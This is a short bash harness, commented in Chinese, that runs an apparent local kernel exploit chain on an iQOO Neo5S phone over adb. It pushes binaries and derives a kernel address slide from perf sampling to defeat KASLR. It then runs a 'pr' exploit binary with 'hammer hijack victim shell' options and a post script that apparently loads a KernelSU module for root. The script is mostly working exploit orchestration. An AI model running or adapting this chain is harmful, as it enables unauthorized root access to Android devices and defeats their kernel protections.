#!/bin/bash
# 2026-12-01: 设备刚完成一次干净重启, 跳过 reboot 直接打(省 400s 等待), 复用 run_ksu.sh 的后半段
export MSYS_NO_PATHCONV=1
ADB="D:/Data/SDK/Android/platform-tools/adb.exe"
W="D:/Data/Work/Project/IQOO-Neo5S/ghostlock"
cd "$W" || exit 1
echo "=== start(no reboot) $(date) ==="
for i in $(seq 1 80); do
  L=$("$ADB" shell cat /proc/loadavg 2>/dev/null | awk '{print int($1)}')
  echo "load iter $i = $L"
  if [ -n "$L" ] && [ "$L" -lt 6 ]; then echo "LOAD OK"; break; fi
  if [ "$i" -ge 30 ]; then echo "LOAD TIMEOUT, go anyway"; break; fi
  sleep 5
done
"$ADB" push build/absmod /data/local/tmp/absmod 2>&1
"$ADB" push post_absmod.sh /data/local/tmp/post_absmod.sh 2>&1
"$ADB" push ../ksu-build/kernelsu_54.ko /data/local/tmp/kernelsu_54.ko 2>&1
"$ADB" shell 'chmod 755 /data/local/tmp/absmod /data/local/tmp/post_absmod.sh; ls -l /data/local/tmp/absmod /data/local/tmp/kernelsu_54.ko'
"$ADB" push build/perfips /data/local/tmp/perfips 2>&1
"$ADB" shell 'chmod 755 /data/local/tmp/perfips; rm -f /data/local/tmp/ips.txt; /data/local/tmp/perfips 15 173 > /data/local/tmp/ips.txt'
"$ADB" pull /data/local/tmp/ips.txt "$W/ips3.txt" 2>&1 | tail -1
SLIDE=$(python "$W/slide_neo5s.py" "$W/ips3.txt" 2>&1 | tail -1)
echo "SLIDE_RESULT: $SLIDE"
S=$(echo "$SLIDE" | grep -oE 'SLIDE [0-9a-f]+' | awk '{print $2}')
echo "S=$S"
if [ -z "$S" ]; then echo "NO SLIDE, abort"; exit 2; fi
"$ADB" push build/prbin /data/local/tmp/pr 2>&1
"$ADB" shell "chmod 755 /data/local/tmp/pr; rm -f /data/local/tmp/pr.log; date; /data/local/tmp/pr $S hammer hijack shape2 sen victim shell ph2=0 ncopy5 shots=25 maxr=8 nph=7 rounds=200 wcpu=6 mcpu=0 kids post=/data/local/tmp/post_absmod.sh"
echo "PR RC=$?"
"$ADB" wait-for-device
sleep 5
"$ADB" shell 'cat /proc/uptime; echo "---tail---"; tail -40 /data/local/tmp/pr.log' 2>&1
echo "done $(date)"
